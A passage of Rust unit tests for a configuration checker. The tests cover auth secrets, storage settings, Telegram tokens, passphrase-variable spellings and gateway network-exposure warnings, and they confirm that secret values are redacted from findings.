                }),
                mqtt: None,
                home_assistant: None,
            },
            ..AppConfig::default()
        };
        let findings = validate(&cfg);
        assert!(
            findings
                .iter()
                .any(|f| f.severity == Severity::Error && f.field == "hardware.automations.dir"),
            "expected error on empty dir: {findings:?}"
        );
    }

    #[test]
    fn automations_risk_ceiling_maiusculo_e_aceito() {
        // O engine normaliza (trim + lowercase), então "R2" é aceito — o
        // check não pode ser mais estrito que a carga.
        use crate::model::{AutomationsConfig, HardwareConfig};
        let cfg = AppConfig {
            hardware: HardwareConfig {
                automations: Some(AutomationsConfig {
                    dir: "rules".to_string(),
                    risk_ceiling: "R2".to_string(),
                }),
                mqtt: None,
                home_assistant: None,
            },
            ..AppConfig::default()
        };
        let findings = validate(&cfg);
        assert!(
            findings
                .iter()
                .all(|f| f.field != "hardware.automations.risk_ceiling"),
            "R2 maiúsculo não deve flag: {findings:?}"
        );
    }

    #[test]
    fn storage_max_patch_bytes_below_min_is_error() {
        use crate::model::StorageConfig;
        let cfg = AppConfig {
            storage: StorageConfig {
                max_patch_bytes: 1024, // < 1 MiB
                ..StorageConfig::default()
            },
            ..AppConfig::default()
        };
        let findings = validate(&cfg);
        assert!(
            findings
                .iter()
                .any(|f| f.severity == Severity::Error && f.field == "storage.max_patch_bytes"),
            "expected error on tiny max_patch_bytes: {findings:?}"
        );
    }

    #[test]
    fn storage_s3_missing_block_is_error() {
        use crate::model::{StorageBackend, StorageConfig};
        let cfg = AppConfig {
            storage: StorageConfig {
                backend: StorageBackend::S3,
                s3: None,
                ..StorageConfig::default()
            },
            ..AppConfig::default()
        };
        let findings = validate(&cfg);
        assert!(
            findings
                .iter()
                .any(|f| f.severity == Severity::Error && f.field == "storage.s3"),
            "expected error on missing s3 block: {findings:?}"
        );
    }

    #[test]
    fn storage_none_backend_is_warning() {
        use crate::model::{StorageBackend, StorageConfig};
        let cfg = AppConfig {
            storage: StorageConfig {
                backend: StorageBackend::None,
                ..StorageConfig::default()
            },
            ..AppConfig::default()
        };
        let findings = validate(&cfg);
        assert!(
            findings
                .iter()
                .any(|f| f.severity == Severity::Warning && f.field == "storage.backend"),
            "expected warning on backend=none: {findings:?}"
        );
    }

    // ── Plan 0046 slice 3: AuthSection validation ─────────────────────────

    #[test]
    fn auth_unknown_jwt_algorithm_is_error() {
        let mut cfg = AppConfig::default();
        cfg.auth.jwt_algorithm = "RS256".into();
        let findings = validate(&cfg);
        assert!(
            findings
                .iter()
                .any(|f| f.severity == Severity::Error && f.field == "auth.jwt_algorithm"),
            "expected error on RS256: {findings:?}"
        );
    }

    #[test]
    fn auth_access_ttl_too_low_is_error() {
        let mut cfg = AppConfig::default();
        cfg.auth.access_token_ttl_secs = 30;
        let findings = validate(&cfg);
        assert!(
            findings
                .iter()
                .any(|f| f.severity == Severity::Error && f.field == "auth.access_token_ttl_secs"),
            "expected error on 30s access TTL: {findings:?}"
        );
    }

    #[test]
    fn auth_access_ttl_too_high_is_error() {
        let mut cfg = AppConfig::default();
        cfg.auth.access_token_ttl_secs = 86_401;
        let findings = validate(&cfg);
        assert!(
            findings
                .iter()
                .any(|f| f.severity == Severity::Error && f.field == "auth.access_token_ttl_secs"),
            "expected error on 86401s access TTL: {findings:?}"
        );
    }

    #[test]
    fn auth_refresh_shorter_than_access_is_error() {
        let mut cfg = AppConfig::default();
        cfg.auth.access_token_ttl_secs = 3600;
        cfg.auth.refresh_token_ttl_secs = 1800;
        let findings = validate(&cfg);
        assert!(
            findings
                .iter()
                .any(|f| f.severity == Severity::Error && f.field == "auth.refresh_token_ttl_secs"),
            "expected error when refresh < access: {findings:?}"
        );
    }

    #[test]
    fn auth_defaults_produce_no_auth_errors() {
        // The default AuthSection must pass all error-severity rules.
        // (A warning about missing env vars may appear and is acceptable.)
        let cfg = AppConfig::default();
        let findings = validate(&cfg);
        assert!(
            findings
                .iter()
                .filter(|f| f.severity == Severity::Error)
                .all(|f| !f.field.starts_with("auth")),
            "default AuthSection produced auth error(s): {findings:?}"
        );
    }

    #[test]
    fn telegram_enabled_without_token_is_warning() {
        let mut cfg = AppConfig::default();
        cfg.channels.insert(
            "telegram".into(),
            crate::model::ChannelConfig {
                channel_type: "telegram".into(),
                enabled: Some(true),
                settings: HashMap::new(),
            },
        );
        // Ensure env var is NOT set for this test
        // (TELEGRAM_BOT_TOKEN is almost certainly absent in CI/test anyway)
        let findings = validate(&cfg);
        assert!(
            findings.iter().any(|f| f.severity == Severity::Warning
                && f.field == "channels.telegram"
                && f.message.contains("TELEGRAM_BOT_TOKEN")),
            "expected warning about missing token: {findings:?}"
        );
    }

    #[test]
    fn telegram_enabled_with_inline_token_no_warning() {
        let mut cfg = AppConfig::default();
        let mut settings = HashMap::new();
        settings.insert(
            "bot_token".to_string(),
            serde_json::json!("fake-token-for-test"),
        );
        cfg.channels.insert(
            "telegram".into(),
            crate::model::ChannelConfig {
                channel_type: "telegram".into(),
                enabled: Some(true),
                settings,
            },
        );
        let findings = validate(&cfg);
        assert!(
            findings.iter().all(|f| f.field != "channels.telegram"),
            "inline token should suppress channel warning: {findings:?}"
        );
    }

    #[test]
    fn disabled_channel_no_token_warning() {
        let mut cfg = AppConfig::default();
        cfg.channels.insert(
            "telegram".into(),
            crate::model::ChannelConfig {
                channel_type: "telegram".into(),
                enabled: Some(false),
                settings: HashMap::new(),
            },
        );
        let findings = validate(&cfg);
        assert!(
            findings.iter().all(|f| f.field != "channels.telegram"),
            "disabled channel should not warn about missing token: {findings:?}"
        );
    }

    #[test]
    fn validate_config_dir_flags_posix_placeholder() {
        // The literal value shipped in `.env.example` line 59.
        let path = PathBuf::from("/custom/config/path");
        let findings = validate_config_dir_inner(&path, true);
        assert!(
            findings.iter().any(|f| f.severity == Severity::Warning
                && f.field == "config_dir"
                && f.message.contains("placeholder")),
            "findings = {findings:?}"
        );
    }

    #[test]
    fn validate_config_dir_flags_generic_path_to_pattern() {
        let path = PathBuf::from("/path/to/garraia");
        let findings = validate_config_dir_inner(&path, false);
        assert!(
            findings
                .iter()
                .any(|f| f.severity == Severity::Warning && f.message.contains("placeholder")),
            "findings = {findings:?}"
        );
    }

    #[test]
    fn validate_config_dir_flags_missing_only_when_env_set() {
        // A real-looking, definitely-not-existing path.
        let path = PathBuf::from("/nonexistent/garraia-test-path-zzz-12345");

        // env_explicitly_set = true => MISSING warning fires.
        let with_env = validate_config_dir_inner(&path, true);
        assert!(
            with_env
                .iter()
                .any(|f| f.severity == Severity::Warning && f.message.contains("does not exist")),
            "with_env should fire MISSING warning: {with_env:?}"
        );

        // env_explicitly_set = false => MISSING warning does NOT fire.
        let without_env = validate_config_dir_inner(&path, false);
        assert!(
            !without_env
                .iter()
                .any(|f| f.message.contains("does not exist")),
            "without_env should NOT fire MISSING warning: {without_env:?}"
        );
    }

    // ── Issue #824: vault-passphrase spelling findings ─────────────────────
    //
    // Env mutation shares the crate-wide ENV_TEST_LOCK with auth::tests —
    // both modules touch the same GarraIA_*/GARRAIA_* variables inside one
    // test binary.

    fn passphrase_env_snapshot() -> (Option<String>, Option<String>) {
        (
            std::env::var("GarraIA_VAULT_PASSPHRASE").ok(),
            std::env::var("GARRAIA_VAULT_PASSPHRASE").ok(),
        )
    }

    fn restore_passphrase_env((legacy, canonical): (Option<String>, Option<String>)) {
        // SAFETY: ENV_TEST_LOCK held by caller.
        unsafe {
            match legacy {
                Some(v) => std::env::set_var("GarraIA_VAULT_PASSPHRASE", v),
                None => std::env::remove_var("GarraIA_VAULT_PASSPHRASE"),
            }
            match canonical {
                Some(v) => std::env::set_var("GARRAIA_VAULT_PASSPHRASE", v),
                None => std::env::remove_var("GARRAIA_VAULT_PASSPHRASE"),
            }
        }
    }

    // #1762: variaveis de ambiente sao case-insensitive no Windows, entao
    // `GarraIA_VAULT_PASSPHRASE` e `GARRAIA_VAULT_PASSPHRASE` sao a MESMA variavel
    // la e a premissa deste teste (duas grafias com valores distintos) nao existe.
    #[cfg(not(windows))]
    #[test]
    fn legacy_passphrase_spelling_yields_deprecation_warning() {
        let _guard = crate::ENV_TEST_LOCK
            .lock()
            .unwrap_or_else(|e| e.into_inner());
        let snapshot = passphrase_env_snapshot();
        // SAFETY: ENV_TEST_LOCK held.
        unsafe {
            std::env::set_var("GarraIA_VAULT_PASSPHRASE", "some-legacy-secret-value");
            std::env::remove_var("GARRAIA_VAULT_PASSPHRASE");
        }

        let findings = validate(&AppConfig::default());
        let hit = findings
            .iter()
            .find(|f| f.field == "env.GarraIA_VAULT_PASSPHRASE")
            .expect("mixed-case spelling must produce a deprecation warning");
        assert!(matches!(hit.severity, Severity::Warning));
        assert!(hit.message.contains("deprecated"));
        // Redaction invariant: presence only, never the value.
        assert!(!hit.message.contains("some-legacy-secret-value"));

        restore_passphrase_env(snapshot);
    }

    /// #1762: no Windows as duas grafias sao a mesma variavel; com so a
    /// canonica definida, `config check` nao pode acusar grafia deprecated
    /// (era o que acontecia, e `--strict` saia com exit 2 numa config correta).
    #[cfg(windows)]
    #[test]
    fn no_windows_so_a_canonica_nao_gera_aviso_de_grafia() {
        let _guard = crate::ENV_TEST_LOCK
            .lock()
            .unwrap_or_else(|e| e.into_inner());
        let snapshot = passphrase_env_snapshot();
        // SAFETY: ENV_TEST_LOCK held.
        unsafe {
            std::env::remove_var("GarraIA_VAULT_PASSPHRASE");
            std::env::set_var("GARRAIA_VAULT_PASSPHRASE", "canonical-secret-value");
        }

        let findings = validate(&AppConfig::default());
        assert!(
            !findings
                .iter()
                .any(|f| f.field == "env.GarraIA_VAULT_PASSPHRASE"
                    || f.field == "env.GARRAIA_VAULT_PASSPHRASE"),
            "nenhum aviso de grafia no Windows: {findings:?}"
        );
        for f in &findings {
            assert!(!f.message.contains("canonical-secret-value"));
        }

        restore_passphrase_env(snapshot);
    }

    #[cfg(not(windows))]
    #[test]
    fn divergent_passphrase_spellings_yield_split_warning() {
        let _guard = crate::ENV_TEST_LOCK
            .lock()
            .unwrap_or_else(|e| e.into_inner());
        let snapshot = passphrase_env_snapshot();
        // SAFETY: ENV_TEST_LOCK held.
        unsafe {
            std::env::set_var("GarraIA_VAULT_PASSPHRASE", "legacy-secret-value");
            std::env::set_var("GARRAIA_VAULT_PASSPHRASE", "canonical-secret-value");
        }

        let findings = validate(&AppConfig::default());
        let hit = findings
            .iter()
            .find(|f| f.field == "env.GARRAIA_VAULT_PASSPHRASE")
            .expect("divergent values across the two spellings must warn");
        assert!(matches!(hit.severity, Severity::Warning));
        assert!(hit.message.contains("DIFFERENT"));
        assert!(!hit.message.contains("legacy-secret-value"));
        assert!(!hit.message.contains("canonical-secret-value"));

        restore_passphrase_env(snapshot);
    }

    #[test]
    fn equal_passphrase_spellings_do_not_warn_about_divergence() {
        let _guard = crate::ENV_TEST_LOCK
            .lock()
            .unwrap_or_else(|e| e.into_inner());
        let snapshot = passphrase_env_snapshot();
        // SAFETY: ENV_TEST_LOCK held.
        unsafe {
            std::env::set_var("GarraIA_VAULT_PASSPHRASE", "same-secret-value");
            std::env::set_var("GARRAIA_VAULT_PASSPHRASE", "same-secret-value");
        }

        let findings = validate(&AppConfig::default());
        assert!(
            !findings
                .iter()
                .any(|f| f.field == "env.GARRAIA_VAULT_PASSPHRASE"),
            "equal values across spellings must not produce the divergence warning"
        );

        restore_passphrase_env(snapshot);
    }

    #[test]
    fn validate_config_dir_quiet_for_real_existing_path() {
        // Use a directory we know exists: the OS temp dir.
        let path = std::env::temp_dir();
        assert!(path.exists(), "precondition: temp_dir must exist");
        let findings = validate_config_dir_inner(&path, true);
        // No placeholder warning (the temp dir path doesn't match any needle),
        // no missing warning (path exists). Should be empty.
        assert!(
            findings.is_empty(),
            "real existing path should produce no findings: {findings:?}"
        );
    }

    // ── Auth env all-or-nothing finding ────────────────────────────────────
    //
    // Env mutation shares the crate-wide ENV_TEST_LOCK with auth::tests and
    // the vault-spelling tests above — same variables, same test binary.

    const AUTH_ENV_TEST_VARS: &[&str] = &[
        "GARRAIA_JWT_SECRET",
        "GARRAIA_REFRESH_HMAC_SECRET",
        "GARRAIA_LOGIN_DATABASE_URL",
        "GARRAIA_SIGNUP_DATABASE_URL",
        "GarraIA_VAULT_PASSPHRASE",
        "GARRAIA_VAULT_PASSPHRASE",
    ];

    fn auth_env_snapshot() -> Vec<(&'static str, Option<String>)> {
        AUTH_ENV_TEST_VARS
            .iter()
            .map(|name| (*name, std::env::var(name).ok()))
            .collect()
    }

    fn restore_auth_env(snapshot: Vec<(&'static str, Option<String>)>) {
        // SAFETY: ENV_TEST_LOCK held by caller.
        unsafe {
            for (name, value) in snapshot {
                match value {
                    Some(v) => std::env::set_var(name, v),
                    None => std::env::remove_var(name),
                }
            }
        }
    }

    /// Issue #925: the operator asked three questions the bare warning did not
    /// answer — is it safe to ignore, how do I fix it, and what breaks without
    /// it. All three have to survive a reword.
    #[test]
    fn missing_auth_env_warning_is_actionable() {
        let _guard = crate::ENV_TEST_LOCK
            .lock()
            .unwrap_or_else(|e| e.into_inner());
        let snapshot = auth_env_snapshot();
        // SAFETY: ENV_TEST_LOCK held.
        unsafe {
            for var in [
                "GARRAIA_JWT_SECRET",
                "GarraIA_VAULT_PASSPHRASE",
                "GARRAIA_VAULT_PASSPHRASE",
                "GARRAIA_REFRESH_HMAC_SECRET",
                "GARRAIA_LOGIN_DATABASE_URL",
                "GARRAIA_SIGNUP_DATABASE_URL",
            ] {
                std::env::remove_var(var);
            }
        }

        let findings = validate(&AppConfig::default());
        let hit = findings
            .iter()
            .find(|f| f.field == "auth" && f.message.contains("none of GARRAIA_JWT_SECRET"))
            .expect("no auth secret at all must warn");
        assert!(matches!(hit.severity, Severity::Warning));
        // The fix, verbatim enough to paste.
        assert!(hit.message.contains("openssl rand -hex 32"));
        // "Is it safe to ignore?" — yes, locally, and the message says which
        // surfaces keep working so the answer is checkable, not a reassurance.
        assert!(hit.message.contains("single-user"));
        assert!(hit.message.contains("mcp-server"));
        // "What stops working?" — the mobile app is the non-obvious one:
        // `MobileAuth` resolves through `AppState::jwt_signing_secret`.
        assert!(hit.message.contains("/chat"));
        assert!(hit.message.contains("docs/auth-config.md"));
        // Honesty guard: setting only this var unlocks nothing (§4 — the wiring
        // is all-or-nothing over four vars AND both Postgres pools). The message
        // must not read as "export this and you are done".
        assert!(hit.message.contains("not this one alone"));

        restore_auth_env(snapshot);
    }

    #[test]
    fn partial_auth_env_yields_all_or_nothing_warning() {
        let _guard = crate::ENV_TEST_LOCK
            .lock()
            .unwrap_or_else(|e| e.into_inner());
        let snapshot = auth_env_snapshot();
        // SAFETY: ENV_TEST_LOCK held.
        unsafe {
            std::env::set_var("GARRAIA_JWT_SECRET", "jwt-test-secret-at-least-32-bytes!!");
            // Empty string must count as missing (validate_secrets rejects it).
            std::env::set_var("GARRAIA_REFRESH_HMAC_SECRET", "");
            std::env::remove_var("GARRAIA_LOGIN_DATABASE_URL");
            std::env::remove_var("GARRAIA_SIGNUP_DATABASE_URL");
            std::env::remove_var("GarraIA_VAULT_PASSPHRASE");
            std::env::remove_var("GARRAIA_VAULT_PASSPHRASE");
        }

        let findings = validate(&AppConfig::default());
        let hit = findings
            .iter()
            .find(|f| f.field == "auth" && f.message.contains("all-or-nothing"))
            .expect("JWT-only env set must warn that auth stays 503");
        assert!(matches!(hit.severity, Severity::Warning));
        assert!(hit.message.contains("GARRAIA_REFRESH_HMAC_SECRET"));
        assert!(hit.message.contains("GARRAIA_LOGIN_DATABASE_URL"));
        assert!(hit.message.contains("GARRAIA_SIGNUP_DATABASE_URL"));
        // Redaction invariant: presence only, never the value.
        assert!(!hit.message.contains("jwt-test-secret"));
        // The "none of ... is set" warning must not fire alongside it.
        assert!(
            !findings
                .iter()
                .any(|f| f.message.contains("none of GARRAIA_JWT_SECRET")),
            "findings = {findings:?}"
        );

        restore_auth_env(snapshot);
    }

    #[test]
    fn complete_auth_env_does_not_warn_all_or_nothing() {
        let _guard = crate::ENV_TEST_LOCK
            .lock()
            .unwrap_or_else(|e| e.into_inner());
        let snapshot = auth_env_snapshot();
        // SAFETY: ENV_TEST_LOCK held.
        unsafe {
            std::env::set_var("GARRAIA_JWT_SECRET", "jwt-test-secret-at-least-32-bytes!!");
            std::env::set_var(
                "GARRAIA_REFRESH_HMAC_SECRET",
                "refresh-test-secret-min-32-bytes!!",
            );
            std::env::set_var(
                "GARRAIA_LOGIN_DATABASE_URL",
                "postgres://garraia_login:pw@localhost:5432/garraia",
            );
            std::env::set_var(
                "GARRAIA_SIGNUP_DATABASE_URL",
                "postgres://garraia_signup:pw@localhost:5432/garraia",
            );
            std::env::remove_var("GarraIA_VAULT_PASSPHRASE");
            std::env::remove_var("GARRAIA_VAULT_PASSPHRASE");
        }

        let findings = validate(&AppConfig::default());
        assert!(
            !findings
                .iter()
                .any(|f| f.message.contains("all-or-nothing")),
            "complete auth env set must not fire the partial-set warning: {findings:?}"
        );

        restore_auth_env(snapshot);
    }

    // ── Bind-exposure finding (gateway.host) ───────────────────────────────

    /// Devolve `HOST`/`PORT` ao estado anterior no `Drop`, para que um
    /// `panic!` dentro do `validate` sob teste nao vaze `HOST=0.0.0.0`
    /// para os testes vizinhos.
    struct RestauraBindEnv {
        antes: (Option<std::ffi::OsString>, Option<std::ffi::OsString>),
    }

    impl RestauraBindEnv {
        /// Chamar so com o `ENV_TEST_LOCK` do crate seguro — e mante-lo
        /// ate depois do drop.
        fn capturar() -> Self {
            Self {
                antes: (std::env::var_os("HOST"), std::env::var_os("PORT")),
            }
        }
    }

    impl Drop for RestauraBindEnv {
        fn drop(&mut self) {
            // SAFETY: construida so sob o `ENV_TEST_LOCK`, que o chamador
            // segura ate depois deste drop (declarada depois do guard).
            unsafe {
                match self.antes.0.take() {
                    Some(v) => std::env::set_var("HOST", v),
                    None => std::env::remove_var("HOST"),
                }
                match self.antes.1.take() {
                    Some(v) => std::env::set_var("PORT", v),
                    None => std::env::remove_var("PORT"),
                }
            }
        }
    }

    /// [`validate`] com `HOST`/`PORT` de mentira, sem tocar no ambiente do
    /// processo e sem lock. Branco vale como ausente, como na leitura real.
    fn validate_com_bind(cfg: &AppConfig, host: Option<&str>, port: Option<&str>) -> Vec<Finding> {
        validate_com_env(
            cfg,
            &Ok(None),
            &BindDaEnv {
                host: normalizar_env(host),
                port: normalizar_env(port),
            },
        )
    }

    /// A regressao do flake: `HOST=0.0.0.0` no processo (sob o lock, como
    /// faz o teste vizinho) nao pode aparecer no `validate` dos testes, mas
    /// o `run_check` de producao continua lendo a env.
    #[test]
    fn validate_nao_le_host_do_processo_mas_run_check_le() {
        let dir = std::env::temp_dir().join(format!(
            "garraia-check-1261-host-{}-{}",
            std::process::id(),
            std::time::SystemTime::now()
                .duration_since(std::time::UNIX_EPOCH)
                .map(|d| d.as_nanos())
                .unwrap_or(0)
        ));
        std::fs::create_dir_all(&dir).expect("dir");
        let loader = ConfigLoader::with_dir(&dir);
        let cfg = AppConfig::default();
        let (puro, producao) = com_bind_env(Some("0.0.0.0"), None, || {
            (validate(&cfg), run_check(&loader, &cfg))
        });
        let _ = std::fs::remove_dir_all(&dir);
        assert!(
            achado_de_exposicao(&puro).is_none(),
            "validate leu HOST do processo: {puro:?}"
        );
        assert!(
            achado_de_exposicao(&producao.findings).is_some(),
            "run_check deixou de ler HOST: {:?}",
            producao.findings
        );
    }

    /// Roda `f` com `HOST`/`PORT` exatamente no estado pedido e devolve o
    /// ambiente como estava — mesmo se `f` entrar em panic. Sob o
    /// `ENV_TEST_LOCK` do crate porque, desde o #1261, `validate` LE essas
    /// duas envs — um teste de bind que nao as fixa passa a depender do
    /// ambiente de quem roda.
    fn com_bind_env<T>(host: Option<&str>, port: Option<&str>, f: impl FnOnce() -> T) -> T {
        let _guard = crate::ENV_TEST_LOCK
            .lock()
            .unwrap_or_else(|e| e.into_inner());
        // Declarado DEPOIS do guard: cai antes dele, ainda sob o lock.
        let _restaura = RestauraBindEnv::capturar();
        // SAFETY: ENV_TEST_LOCK held.
        unsafe {
            match host {
                Some(v) => std::env::set_var("HOST", v),
                None => std::env::remove_var("HOST"),
            }
            match port {
                Some(v) => std::env::set_var("PORT", v),
                None => std::env::remove_var("PORT"),
            }
        }
        f()
    }

    /// O achado de exposicao de rede. Mora em `gateway.host` como o de
    /// chave morta, entao e a mensagem que os distingue.
    fn achado_de_exposicao(findings: &[Finding]) -> Option<&Finding> {
        findings.iter().find(|f| {
            f.field == "gateway.host"
                && (f.message.contains("listens on every interface")
                    || f.message.contains("not a loopback address"))
        })
    }

    /// O achado de chave do arquivo que o start nao le, por campo.
    fn achado_de_chave_morta<'a>(findings: &'a [Finding], campo: &str) -> Option<&'a Finding> {
        findings
            .iter()
            .find(|f| f.field == campo && f.message.contains("is deprecated and not read by"))
    }

    /// O achado de hostname que o check nao consegue julgar.
    fn achado_de_hostname(findings: &[Finding]) -> Option<&Finding> {
        findings
            .iter()
            .find(|f| f.field == "gateway.host" && f.message.contains("cannot tell"))
    }

    /// O guard devolve o ambiente mesmo quando o corpo entra em panic —
    /// senao um teste quebrado vazaria `HOST=0.0.0.0` para os vizinhos.
    #[test]
    fn restaura_bind_env_devolve_o_ambiente_mesmo_com_panic() {
        let _guard = crate::ENV_TEST_LOCK
            .lock()
            .unwrap_or_else(|e| e.into_inner());
        let _ambiente = RestauraBindEnv::capturar();
        // SAFETY: ENV_TEST_LOCK held.
        unsafe {
            std::env::set_var("HOST", "antes");
            std::env::set_var("PORT", "1111");
        }
        let resultado = std::panic::catch_unwind(std::panic::AssertUnwindSafe(|| {
            let _restaura = RestauraBindEnv::capturar();
            // SAFETY: ENV_TEST_LOCK held.
            unsafe {
                std::env::set_var("HOST", "0.0.0.0");
                std::env::remove_var("PORT");
            }
            panic!("corpo do teste quebrou");
        }));
        assert!(resultado.is_err(), "o panic tem de propagar");
        assert_eq!(
            std::env::var_os("HOST").as_deref(),
            Some(std::ffi::OsStr::new("antes")),
            "HOST tem de voltar ao valor de antes do panic"
        );
        assert_eq!(
            std::env::var_os("PORT").as_deref(),
            Some(std::ffi::OsStr::new("1111")),
            "PORT removida dentro do corpo tem de ser reposta"
        );
    }

    /// Um arquivo em `0.0.0.0` sem env NAO expoe nada: o start nem le a
    /// chave. O que o check diz e exatamente isso — chave morta — e nunca
    /// mais "binds all interfaces" sobre um valor que nao sobe.
    #[test]
    fn arquivo_em_todas_as_interfaces_sem_env_e_chave_morta_nao_exposicao() {
        let mut cfg = AppConfig::default();
        cfg.gateway.host = "0.0.0.0".into();
        let findings = validate_com_bind(&cfg, None, None);
        assert!(
            achado_de_exposicao(&findings).is_none(),
            "sem HOST, o bind e o default do clap (loopback): {findings:?}"
        );
        let hit = achado_de_chave_morta(&findings, "gateway.host").unwrap_or_else(|| {
            panic!("o 0.0.0.0 do arquivo tem de ser reportado como nao lido: {findings:?}")
        });
        assert!(matches!(hit.severity, Severity::Warning));
        assert!(
            hit.message.contains("gateway.host=`0.0.0.0`")
                && hit.message.contains("127.0.0.1:3888"),
            "o achado nomeia a chave morta e o que sobe de fato: {hit:?}"
        );
        assert!(
            !hit.message.contains("binds all interfaces") && !hit.message.contains("(config file)"),
            "nada de fingir exposicao sobre um valor morto: {hit:?}"
        );
    }

    /// Idem para as grafias IPv6 do "toda interface" no arquivo.
    #[test]
    fn arquivo_em_ipv6_todas_as_interfaces_sem_env_e_chave_morta() {
        for host in ["::", "[::]"] {
            let mut cfg = AppConfig::default();
            cfg.gateway.host = host.into();
            let findings = validate_com_bind(&cfg, None, None);
            assert!(
                achado_de_exposicao(&findings).is_none(),
                "{host} no arquivo nao sobe, logo nao expoe: {findings:?}"
            );
            assert!(
                achado_de_chave_morta(&findings, "gateway.host").is_some(),
                "{host} no arquivo tem de virar achado de chave morta: {findings:?}"
            );
        }
    }

    #[test]
    fn bind_loopback_does_not_warn_about_exposure() {
        // AppConfig::default() binds 127.0.0.1:3888 — igual ao default do
        // clap, entao nem chave morta ha para reportar.
        let findings = validate_com_bind(&AppConfig::default(), None, None);
        assert!(
            !findings
                .iter()
                .any(|f| f.field == "gateway.host" || f.field == "gateway.port"),
            "loopback bind must not fire any bind finding: {findings:?}"
        );
    }

    /// api_key + TLS cobrem o bind aberto — e com o arquivo igual a env,
    /// nem chave morta ha.
    #[test]
    fn bind_all_interfaces_with_api_key_and_tls_does_not_warn() {
        let mut cfg = AppConfig::default();
        cfg.gateway.host = "0.0.0.0".into();
        cfg.gateway.api_key = Some("test-gateway-bearer".into());
        cfg.gateway.tls_cert_path = Some("/etc/garraia/tls/cert.pem".into());
        cfg.gateway.tls_key_path = Some("/etc/garraia/tls/key.pem".into());
        let findings = validate_com_bind(&cfg, Some("0.0.0.0"), None);
        assert!(
            !findings.iter().any(|f| f.field == "gateway.host"),
            "api_key + TLS on HOST=0.0.0.0 must not warn: {findings:?}"
        );
    }

    // ── #1261: o bind que vale e o efetivo — env, senao default do clap ───

    /// A funcao pura: sem env, manda o default do clap — nunca o arquivo,
    /// que nem entra na assinatura.
    #[test]
    fn bind_efetivo_sem_env_usa_o_default_do_clap() {
        let bind = bind_efetivo(None, None);
        assert_eq!(bind.host, HOST_DEFAULT);
        assert_eq!(bind.port, PORT_DEFAULT);
        assert_eq!(bind.host_source, FonteDoBind::DefaultDoClap);
        assert_eq!(bind.port_source, FonteDoBind::DefaultDoClap);
    }

    /// Com env, manda a env — e cada metade tem origem propria.
    #[test]
    fn bind_efetivo_com_env_vence_o_default() {
        let bind = bind_efetivo(Some("0.0.0.0"), None);
        assert_eq!(bind.host, "0.0.0.0");
        assert_eq!(bind.host_source, FonteDoBind::Env);
        assert_eq!(bind.port, PORT_DEFAULT, "sem PORT, a porta e a do clap");
        assert_eq!(bind.port_source, FonteDoBind::DefaultDoClap);

        let bind = bind_efetivo(None, Some("4000"));
        assert_eq!(bind.port, 4000);
        assert_eq!(bind.port_source, FonteDoBind::Env);
        assert_eq!(bind.host, HOST_DEFAULT);
        assert_eq!(bind.host_source, FonteDoBind::DefaultDoClap);
    }

    /// `PORT` que o clap recusaria nao vira bind nenhum — cai no default.
    #[test]
    fn bind_efetivo_ignora_porta_invalida() {
        for invalida in ["", "nao-e-numero", "70000", "-1"] {
            let bind = bind_efetivo(None, Some(invalida));
            assert_eq!(bind.port, PORT_DEFAULT, "PORT={invalida:?}");
            assert_eq!(
                bind.port_source,
                FonteDoBind::DefaultDoClap,
                "PORT={invalida:?}"
            );
        }
    }

    /// As constantes espelhadas nao podem divergir do `default_value` que
    /// o clap aplica em `Commands::Start` — este teste le o fonte da CLI.
    /// E prende tambem a ressalva sobre `garra restart`: se ele passar a
    /// ler `HOST`/`PORT`, o texto do achado e docs/auth-config.md 5.1
    /// precisam mudar junto.
    #[test]
    fn defaults_do_clap_espelham_o_main_da_cli() {
        let fonte = include_str!("../../garraia-cli/src/main.rs");
        let variante = |nome: &str| -> &str {
            let inicio = fonte
                .find(nome)
                .unwrap_or_else(|| panic!("`{nome}` precisa existir em main.rs"));
            let fim = fonte[inicio..]
                .find("\n    },")
                .map_or(fonte.len(), |n| inicio + n);
            &fonte[inicio..fim]
        };

        let start = variante("Start {");
        let host = format!("env = \"{HOST_ENV}\", default_value = \"{HOST_DEFAULT}\"");
        let port = format!("env = \"{PORT_ENV}\", default_value = \"{PORT_DEFAULT}\"");
        assert!(
            start.contains(&host),
            "`Commands::Start` precisa declarar `{host}` — se o default mudou, \
             atualize HOST_DEFAULT em check.rs"
        );
        assert!(
            start.contains(&port),
            "`Commands::Start` precisa declarar `{port}` — se o default mudou, \
             atualize PORT_DEFAULT em check.rs"
        );
        assert!(
            fonte.contains("default_value = \"127.0.0.1\"")
                && fonte.contains("default_value = \"3888\""),
            "os literais do clap sumiram do main.rs"
        );

        // #1261: `restart` le HOST/PORT como o `start` (paridade) — sem isto
        // um `restart` num pod RunPod religava em loopback em silencio.
        let restart = variante("Restart {");
        assert!(
            restart.contains(&host) && restart.contains(&port),
            "`Commands::Restart` precisa declarar `{host}` e `{port}`, como o Start"
        );
    }

    /// O caso que o #1261 relata: arquivo seguro, `HOST=0.0.0.0`, e o
    /// `config check` passando calado enquanto o gateway sobe aberto.
    ///
    /// Este e o teste de regressao: quem voltar a ler so
    /// `config.gateway.host` derruba ele.
    #[test]
    fn host_env_expoe_o_bind_mesmo_com_arquivo_em_loopback() {
        let cfg = AppConfig::default();
        assert_eq!(cfg.gateway.host, "127.0.0.1", "premissa do teste");
        let findings = validate_com_bind(&cfg, Some("0.0.0.0"), None);
        let hit = achado_de_exposicao(&findings)
            .unwrap_or_else(|| panic!("HOST=0.0.0.0 abre o gateway e tem de avisar: {findings:?}"));
        // #1261 decisao A: o start recusa isto, entao o check diz Error.
        assert!(matches!(hit.severity, Severity::Error), "{hit:?}");
        assert!(hit.message.contains("will REFUSE"), "{hit:?}");
        assert!(
            hit.message.contains("HOST=`0.0.0.0`"),
            "o achado tem de nomear a env como origem: {hit:?}"
        );
        assert!(
            hit.message.contains("clap default `127.0.0.1`"),
            "e dizer que a env cobriu o default do clap, nao o arquivo: {hit:?}"
        );
        assert!(
            !hit.message.contains("from the config file"),
            "o start nunca le o arquivo; o achado nao pode dizer o contrario: {hit:?}"
        );
        assert!(
            achado_de_chave_morta(&findings, "gateway.host").is_some(),
            "o 127.0.0.1 do arquivo que a env cobriu e chave morta: {findings:?}"
        );
    }

    /// E a volta: um arquivo em `0.0.0.0` que a env cobre com loopback nao
    /// e reportado como exposto, porque nao e isso que sobe — mas a chave
    /// morta e dita.
    #[test]
    fn host_env_em_loopback_cala_o_aviso_do_arquivo() {
        let mut cfg = AppConfig::default();
        cfg.gateway.host = "0.0.0.0".into();
        let findings = validate_com_bind(&cfg, Some("127.0.0.1"), None);
        assert!(
            achado_de_exposicao(&findings).is_none(),
